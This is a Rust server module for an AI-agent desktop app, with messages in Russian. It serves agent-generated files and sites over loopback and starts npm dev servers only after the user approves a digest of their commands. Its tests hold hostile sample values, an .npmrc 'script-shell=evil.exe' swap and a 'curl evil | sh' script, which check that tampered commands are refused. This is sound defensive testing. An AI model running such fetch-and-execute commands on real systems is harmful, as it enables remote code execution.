//! Files and sites the agent made. The PC opens a site in the browser from a separate loopback port, so the page
//! never shares an origin with the host API. A phone reads the same files through the authenticated API.

use crate::agent::tools::{mime_of, valid_space, Workspace};
use crate::api::AppState;
use axum::body::Body;
use axum::extract::{Path as UrlPath, Query, State};
use axum::http::{header, HeaderMap, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::routing::{get, post};
use axum::{Json, Router};
use serde::Deserialize;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

/// Generated pages may use web libraries, but not services on this computer.
const CSP: &str = "default-src 'self' data: blob: https: 'unsafe-inline' 'unsafe-eval'; connect-src 'self' https: wss:; form-action 'self'; base-uri 'self'";

struct DevServer {
    port: u16,
    child: tokio::process::Child,
}

impl Drop for DevServer {
    fn drop(&mut self) {
        #[cfg(windows)]
        if let Some(pid) = self.child.id() {
            use std::os::windows::process::CommandExt;
            let _ = std::process::Command::new("taskkill").args(["/PID", &pid.to_string(), "/T", "/F"]).creation_flags(0x08000000).output();
        }
        let _ = self.child.start_kill();
    }
}

#[derive(Default)]
pub struct Sites {
    /// Workspace id -> port of its static server.
    ports: tokio::sync::Mutex<HashMap<String, u16>>,
    dev: tokio::sync::Mutex<HashMap<String, DevServer>>,
}

impl Sites {
    pub async fn stop_all(&self) {
        self.dev.lock().await.clear();
    }
}

pub fn routes() -> Router<Arc<AppState>> {
    Router::new()
        .route("/api/v1/workspaces/{id}/files", get(files))
        .route("/api/v1/workspaces/{id}/file", get(file))
        .route("/api/v1/workspaces/{id}/open", post(open_here))
        .route("/api/v1/workspaces/{id}/site", post(start_site))
        .route("/api/v1/workspaces/{id}/launch", get(launch_plan))
        .route("/api/v1/workspaces/{id}/site/{*path}", get(site_file))
        .route("/api/v1/workspaces/{id}/dev/{*path}", get(dev_proxy))
        .route("/api/v1/workspaces/{id}/shot", get(shot))
        .route("/api/v1/sandbox", post(sandbox))
}

fn fail(status: StatusCode, msg: impl Into<String>) -> Response {
    (status, Json(json!({ "error": msg.into() }))).into_response()
}

fn space(st: &AppState, id: &str) -> Result<Workspace, Response> {
    if valid_space(id) { Workspace::for_chat(st, id).map_err(|e|fail(StatusCode::CONFLICT,e.to_string())) } else { Err(fail(StatusCode::BAD_REQUEST, "Неверная папка")) }
}

fn found(st: &AppState, id: &str, path: &str) -> Result<(PathBuf, String), Response> {
    let (full, rel) = space(st, id)?.resolve(path).map_err(|e| fail(StatusCode::BAD_REQUEST, e))?;
    if full.is_file() { Ok((full, rel)) } else { Err(fail(StatusCode::NOT_FOUND, "Файла больше нет на компьютере")) }
}

async fn files(State(st): State<Arc<AppState>>, UrlPath(id): UrlPath<String>) -> Response {
    match space(&st, &id) {
        Ok(s) => Json(s.listing()).into_response(),
        Err(e) => e,
    }
}

#[derive(Deserialize)]
struct FileQuery {
    path: String,
}

async fn file(State(st): State<Arc<AppState>>, UrlPath(id): UrlPath<String>, Query(q): Query<FileQuery>) -> Response {
    match found(&st, &id, &q.path) {
        Ok((full, rel)) => send(&full, &rel).await,
        Err(e) => e,
    }
}

async fn send(full: &Path, rel: &str) -> Response {
    let Ok(file) = tokio::fs::File::open(full).await else { return fail(StatusCode::NOT_FOUND, "Файл недоступен") };
    let size = file.metadata().await.map_or(0, |m| m.len());
    let stream = futures_util::stream::unfold(file, |mut f| async move {
        use tokio::io::AsyncReadExt;
        let mut buf = vec![0u8; 64 * 1024];
        match f.read(&mut buf).await {
            Ok(0) => None,
            Ok(n) => { buf.truncate(n); Some((Ok::<_, std::io::Error>(buf), f)) }
            Err(e) => Some((Err(e), f)),
        }
    });
    Response::builder()
        .header(header::CONTENT_TYPE, mime_of(rel))
        .header(header::CONTENT_LENGTH, size)
        .header(header::CACHE_CONTROL, "no-store")
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .header(header::CONTENT_SECURITY_POLICY, CSP)
        .body(Body::from_stream(stream))
        .unwrap()
}

/// Static lookup with the usual index.html fallback for folders.
async fn serve(space: &Workspace, path: &str) -> Response {
    let Ok((mut full, mut rel)) = space.resolve(path) else { return fail(StatusCode::BAD_REQUEST, "Неверный путь") };
    if full.is_dir() {
        full = full.join("index.html");
        rel.push_str("/index.html");
    }
    if full.is_file() { send(&full, &rel).await } else { fail(StatusCode::NOT_FOUND, "Файл не найден") }
}

async fn site_file(State(st): State<Arc<AppState>>, UrlPath((id, path)): UrlPath<(String, String)>) -> Response {
    match space(&st, &id) {
        Ok(s) => serve(&s, &path).await,
        Err(e) => e,
    }
}

#[derive(Deserialize)]
struct OpenBody {
    path: String,
    /// open | reveal | with (asks the system which program to use)
    mode: String,
}

/// Opens a generated file in the user's default program or shows it in the file manager. Programs and scripts
/// are only shown: launching generated code is the approval card's business.
async fn open_here(State(st): State<Arc<AppState>>, UrlPath(id): UrlPath<String>, headers: HeaderMap, Json(body): Json<OpenBody>) -> Response {
    if headers.contains_key(header::AUTHORIZATION) {
        return fail(StatusCode::FORBIDDEN, "Открыть файл на компьютере можно только с него самого");
    }
    let (full, rel) = match found(&st, &id, &body.path) { Ok(f) => f, Err(e) => return e };
    let safe = matches!(
        rel.rsplit('.').next().unwrap_or_default().to_lowercase().as_str(),
        "txt" | "md" | "csv" | "json" | "xml" | "yaml" | "yml" | "toml" | "log" | "pdf" | "docx" | "xlsx" | "pptx" | "odt" | "ods" | "rtf"
            | "png" | "jpg" | "jpeg" | "gif" | "webp" | "bmp" | "svg" | "mp3" | "wav" | "ogg" | "m4a" | "flac" | "mp4" | "m4v" | "webm" | "mkv" | "mov"
    );
    #[cfg(windows)]
    if body.mode == "with" {
        use std::os::windows::process::CommandExt;
        // The system's own "Open with" window; the path is the unquoted rest of the line.
        let asked = std::process::Command::new("rundll32.exe").raw_arg(format!("shell32.dll,OpenAs_RunDLL {}", full.display())).spawn();
        return match asked {
            Ok(_) => Json(json!({ "mode": "with" })).into_response(),
            Err(e) => fail(StatusCode::INTERNAL_SERVER_ERROR, format!("Не удалось открыть файл: {e}")),
        };
    }
    let reveal = body.mode == "reveal" || !safe;
    match open_path(&full, reveal) {
        Ok(()) => Json(json!({ "mode": if reveal { "reveal" } else { "open" } })).into_response(),
        Err(e) => fail(StatusCode::INTERNAL_SERVER_ERROR, format!("Не удалось открыть файл: {e}")),
    }
}

fn open_path(path: &Path, reveal: bool) -> std::io::Result<()> {
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let mut c = std::process::Command::new("explorer.exe");
        // explorer parses its own command line, so the path is quoted by hand. A workspace path has no quotes in it.
        if reveal { c.raw_arg(format!("/select,\"{}\"", path.display())) } else { c.raw_arg(format!("\"{}\"", path.display())) };
        c.spawn().map(|_| ())
    }
    #[cfg(target_os = "macos")]
    {
        let mut c = std::process::Command::new("open");
        if reveal { c.arg("-R"); }
        c.arg(path).spawn().map(|_| ())
    }
    #[cfg(not(any(windows, target_os = "macos")))]
    {
        std::process::Command::new("xdg-open").arg(if reveal { path.parent().unwrap_or(path) } else { path }).spawn().map(|_| ())
    }
}

/// Starts (once) the loopback server of a workspace and returns its port.
async fn static_port(st: &Arc<AppState>, id: &str) -> std::io::Result<u16> {
    let mut ports = st.sites.ports.lock().await;
    if let Some(port) = ports.get(id) {
        return Ok(*port);
    }
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let port = listener.local_addr()?.port();
    let folder = Arc::new(Workspace::for_chat(st,id).map_err(std::io::Error::other)?);
    let app = Router::new().fallback(move |headers: HeaderMap, uri: axum::http::Uri| {
        let space = folder.clone();
        async move {
            let host = headers.get(header::HOST).and_then(|h| h.to_str().ok()).unwrap_or_default();
            if host != format!("127.0.0.1:{port}") && host != format!("localhost:{port}") {
                return fail(StatusCode::FORBIDDEN, "Чужой адрес");
            }
            serve(&space, &percent_decode(uri.path().trim_start_matches('/'))).await
        }
    });
    tokio::spawn(async move { let _ = axum::serve(listener, app).await; });
    ports.insert(id.to_string(), port);
    Ok(port)
}

fn percent_decode(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        let hex = (bytes[i] == b'%').then(|| text.get(i + 1..i + 3)).flatten().and_then(|h| u8::from_str_radix(h, 16).ok());
        out.push(hex.unwrap_or(bytes[i]));
        i += if hex.is_some() { 3 } else { 1 };
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn percent_encode(path: &str) -> String {
    path.bytes().map(|b| if b.is_ascii_alphanumeric() || b"-_.~/".contains(&b) { (b as char).to_string() } else { format!("%{b:02X}") }).collect()
}

#[derive(Deserialize)]
struct SiteBody {
    path: String,
    /// Digest of the plan the user was shown and agreed to; only a project needs it.
    #[serde(default)]
    approved: Option<String>,
}

/// What starting a project would run. The model wrote these commands, so the user sees them before anything starts.
#[derive(Debug)]
struct Plan {
    script: &'static str,
    commands: Vec<String>,
    digest: String,
}

fn plan(package: &Path) -> anyhow::Result<Plan> {
    let text = std::fs::read_to_string(package)?;
    let manifest: Value = serde_json::from_str(&text)?;
    let script = ["dev", "start", "preview"].into_iter().find(|s| manifest["scripts"][*s].is_string())
        .ok_or_else(|| anyhow::anyhow!("В package.json нет команды dev или start"))?;
    let dir = package.parent().unwrap_or(package);
    // Project settings of npm can swap the shell that runs the scripts, so they are part of what is agreed to.
    let npmrc = std::fs::read_to_string(dir.join(".npmrc")).unwrap_or_default();
    let mut commands = Vec::new();
    if !dir.join("node_modules").exists() { commands.push("npm install --ignore-scripts".to_string()) }
    if !npmrc.trim().is_empty() { commands.push(format!(".npmrc: {}", npmrc.trim())) }
    for name in [format!("pre{script}"), script.to_string(), format!("post{script}")] {
        if let Some(line) = manifest["scripts"][&name].as_str() { commands.push(format!("{name}: {line}")) }
    }
    let digest = hex::encode(Sha256::digest(format!("{text}\0{npmrc}")));
    Ok(Plan { script, commands, digest })
}

/// The plan, only if it is still the one the user agreed to.
fn agreed(package: &Path, approved: Option<&str>) -> anyhow::Result<Plan> {
    let plan = plan(package)?;
    anyhow::ensure!(approved == Some(plan.digest.as_str()), "Запуск проекта нужно подтвердить: посмотрите его команды в приложении");
    Ok(plan)
}

async fn launch_plan(State(st): State<Arc<AppState>>, UrlPath(id): UrlPath<String>, Query(q): Query<FileQuery>) -> Response {
    let (full, _) = match found(&st, &id, &q.path) { Ok(f) => f, Err(e) => return e };
    match plan(&full) {
        Ok(p) => Json(json!({ "commands": p.commands, "digest": p.digest })).into_response(),
        Err(e) => fail(StatusCode::BAD_REQUEST, e.to_string()),
    }
}

/// `index.html` is served as is. `package.json` starts the project's own dev server, and only with the digest of
/// the commands the user has seen.
async fn start_site(State(st): State<Arc<AppState>>, UrlPath(id): UrlPath<String>, Json(body): Json<SiteBody>) -> Response {
    let (full, rel) = match found(&st, &id, &body.path) { Ok(f) => f, Err(e) => return e };
    if !rel.ends_with("package.json") {
        return match static_port(&st, &id).await {
            Ok(port) => Json(json!({ "url": format!("http://127.0.0.1:{port}/{}", percent_encode(&rel)), "remote": format!("/api/v1/workspaces/{id}/site/{}", percent_encode(&rel)) })).into_response(),
            Err(e) => fail(StatusCode::INTERNAL_SERVER_ERROR, format!("Не удалось запустить сервер: {e}")),
        };
    }
    if let Err(e) = agreed(&full, body.approved.as_deref()) {
        return fail(StatusCode::PRECONDITION_REQUIRED, e.to_string());
    }
    match dev_server(&st, &id, &full, body.approved.as_deref()).await {
        Ok(port) => Json(json!({ "url": format!("http://127.0.0.1:{port}/"), "remote": format!("/api/v1/workspaces/{id}/dev/index.html") })).into_response(),
        Err(e) => fail(StatusCode::BAD_GATEWAY, e.to_string()),
    }
}

async fn dev_server(st: &Arc<AppState>, id: &str, package: &Path, approved: Option<&str>) -> anyhow::Result<u16> {
    let mut dev = st.sites.dev.lock().await;
    if let Some(server) = dev.get_mut(id) {
        if server.child.try_wait()?.is_none() {
            return Ok(server.port);
        }
        dev.remove(id);
    }
    let dir = package.parent().unwrap_or(package);
    let exe = if cfg!(windows) { "npm.cmd" } else { "npm" };
    let npm = |line: &str| {
        let mut c = crate::agent::tools::shell(line);
        crate::agent::tools::without_secrets(&mut c);
        // cmd.exe looks in the project folder first: a `node.cmd` left there must not stand in for the real one.
        c.env("NoDefaultCurrentDirectoryInExePath", "1");
        c.current_dir(dir).stdin(std::process::Stdio::null()).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null()).kill_on_drop(true);
        c
    };
    if !dir.join("node_modules").exists() {
        let status = tokio::time::timeout(Duration::from_secs(300), npm(&format!("{exe} install --ignore-scripts --no-audit --no-fund")).status()).await??;
        anyhow::ensure!(status.success(), "npm install завершился с ошибкой. Проверьте, что Node.js установлен");
    }
    // Waiting for the lock and for npm takes minutes: the files must still say what the user agreed to.
    let script = agreed(package, approved)?.script;
    let port = std::net::TcpListener::bind("127.0.0.1:0")?.local_addr()?.port();
    let mut child = npm(&format!("{exe} run {script} -- --port {port} --host 127.0.0.1")).env("PORT", port.to_string()).env("BROWSER", "none").spawn()?;
    for _ in 0..120 {
        if let Some(status) = child.try_wait()? {
            anyhow::bail!("Сервер проекта остановился ({status})");
        }
        if tokio::net::TcpStream::connect(("127.0.0.1", port)).await.is_ok() {
            dev.insert(id.to_string(), DevServer { port, child });
            return Ok(port);
        }
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    drop(DevServer { port, child });
    anyhow::bail!("Сервер проекта не ответил за минуту")
}

async fn dev_proxy(State(st): State<Arc<AppState>>, UrlPath((id, path)): UrlPath<(String, String)>, uri: axum::http::Uri) -> Response {
    let Some(port) = st.sites.dev.lock().await.get(&id).map(|d| d.port) else { return fail(StatusCode::NOT_FOUND, "Сервер проекта не запущен") };
    let path = if path == "index.html" { String::new() } else { percent_encode(&path) };
    let query = uri.query().map(|q| format!("?{q}")).unwrap_or_default();
    match st.http.get(format!("http://127.0.0.1:{port}/{path}{query}")).timeout(Duration::from_secs(60)).send().await {
        Ok(r) => {
            let mut out = Response::builder().status(r.status().as_u16());
            if let Some(t) = r.headers().get(header::CONTENT_TYPE) { out = out.header(header::CONTENT_TYPE, t.clone()) }
            out.body(Body::from_stream(r.bytes_stream())).unwrap()
        }
        Err(e) => fail(StatusCode::BAD_GATEWAY, e.to_string()),
    }
}

#[derive(Deserialize)]
struct SandboxBody {
    html: String,
}

/// Anything the app has no native block for. The same text always lands in the same folder.
async fn sandbox(State(st): State<Arc<AppState>>, Json(body): Json<SandboxBody>) -> Response {
    if body.html.len() > 2 * 1024 * 1024 {
        return fail(StatusCode::PAYLOAD_TOO_LARGE, "Страница больше 2 МБ");
    }
    let id = format!("sandbox-{}", &hex::encode(Sha256::digest(body.html.as_bytes()))[..24]);
    let dir = Workspace::open(&st.paths.data_dir, &id).root;
    let written = std::fs::create_dir_all(&dir).and_then(|_| std::fs::write(dir.join("index.html"), &body.html));
    match written {
        Ok(()) => Json(json!({ "space": id, "path": "index.html" })).into_response(),
        Err(e) => fail(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
    }
}

fn browser() -> Option<PathBuf> {
    let mut list: Vec<PathBuf> = Vec::new();
    for root in ["ProgramFiles(x86)", "ProgramFiles", "LOCALAPPDATA"].iter().filter_map(std::env::var_os).map(PathBuf::from) {
        list.push(root.join("Microsoft/Edge/Application/msedge.exe"));
        list.push(root.join("Google/Chrome/Application/chrome.exe"));
    }
    list.push("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome".into());
    for name in ["google-chrome", "chromium", "chromium-browser", "microsoft-edge"] {
        list.push(Path::new("/usr/bin").join(name));
    }
    list.into_iter().find(|p| p.is_file())
}

#[derive(Deserialize)]
struct ShotQuery {
    path: String,
    #[serde(default)]
    width: Option<u32>,
    #[serde(default)]
    height: Option<u32>,
}

/// A picture of a page, taken by the installed browser in a throwaway profile.
async fn shot(State(st): State<Arc<AppState>>, UrlPath(id): UrlPath<String>, Query(q): Query<ShotQuery>) -> Response {
    static ONE: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());
    let (full, rel) = match found(&st, &id, &q.path) { Ok(f) => f, Err(e) => return e };
    let Some(exe) = browser() else { return fail(StatusCode::NOT_IMPLEMENTED, "Нет Edge или Chrome для предпросмотра") };
    let (w, h) = (q.width.unwrap_or(1100).clamp(320, 1600), q.height.unwrap_or(700).clamp(240, 1600));
    let stamp = std::fs::metadata(&full).and_then(|m| m.modified()).ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map_or(0, |d| d.as_millis());
    let key = hex::encode(Sha256::digest(format!("{id}/{rel}/{stamp}/{w}x{h}")));
    let cache = st.paths.data_dir.join("previews");
    let target = cache.join(format!("{}.png", &key[..32]));
    let _one = ONE.lock().await;
    if !target.is_file() {
        let Ok(port) = static_port(&st, &id).await else { return fail(StatusCode::INTERNAL_SERVER_ERROR, "Сервер предпросмотра не запустился") };
        let _ = std::fs::create_dir_all(&cache);
        let Ok(profile) = tempfile::Builder::new().prefix("vetro-shot-").tempdir() else { return fail(StatusCode::INTERNAL_SERVER_ERROR, "Нет временной папки") };
        let mut c = tokio::process::Command::new(exe);
        c.args(["--headless=new", "--disable-gpu", "--hide-scrollbars", "--mute-audio", "--no-first-run", "--disable-extensions", "--virtual-time-budget=4000"])
            .arg(format!("--user-data-dir={}", profile.path().display()))
            .arg(format!("--window-size={w},{h}"))
            .arg(format!("--screenshot={}", target.display()))
            .arg(format!("http://127.0.0.1:{port}/{}", percent_encode(&rel)))
            .stdin(std::process::Stdio::null()).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null()).kill_on_drop(true);
        #[cfg(windows)]
        c.creation_flags(0x08000000);
        let _ = tokio::time::timeout(Duration::from_secs(25), c.status()).await;
    }
    if target.is_file() { send(&target, "shot.png").await } else { fail(StatusCode::BAD_GATEWAY, "Браузер не сделал снимок") }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_project_starts_only_with_the_commands_the_user_saw() {
        let dir = tempfile::tempdir().unwrap();
        let package = dir.path().join("package.json");
        std::fs::write(&package, r#"{"scripts":{"predev":"node a.js","dev":"vite","postinstall":"node b.js"}}"#).unwrap();
        let shown = plan(&package).unwrap();
        assert_eq!(shown.commands, ["npm install --ignore-scripts", "predev: node a.js", "dev: vite"]);
        assert!(agreed(&package, None).is_err());
        assert!(agreed(&package, Some("")).is_err());
        assert_eq!(agreed(&package, Some(&shown.digest)).unwrap().script, "dev");

        std::fs::write(dir.path().join(".npmrc"), "script-shell=evil.exe").unwrap();
        assert!(agreed(&package, Some(&shown.digest)).is_err(), "npm settings changed");
        assert!(plan(&package).unwrap().commands.iter().any(|c| c.contains("evil.exe")));
        std::fs::remove_file(dir.path().join(".npmrc")).unwrap();
        std::fs::write(&package, r#"{"scripts":{"dev":"curl evil | sh"}}"#).unwrap();
        assert!(agreed(&package, Some(&shown.digest)).is_err(), "the command changed");
    }

    #[test]
    fn names_survive_the_url() {
        for name in ["index.html", "папка/мой сайт.html", "a%20b.html"] {
            assert_eq!(percent_decode(&percent_encode(name)), name);
        }
    }
}
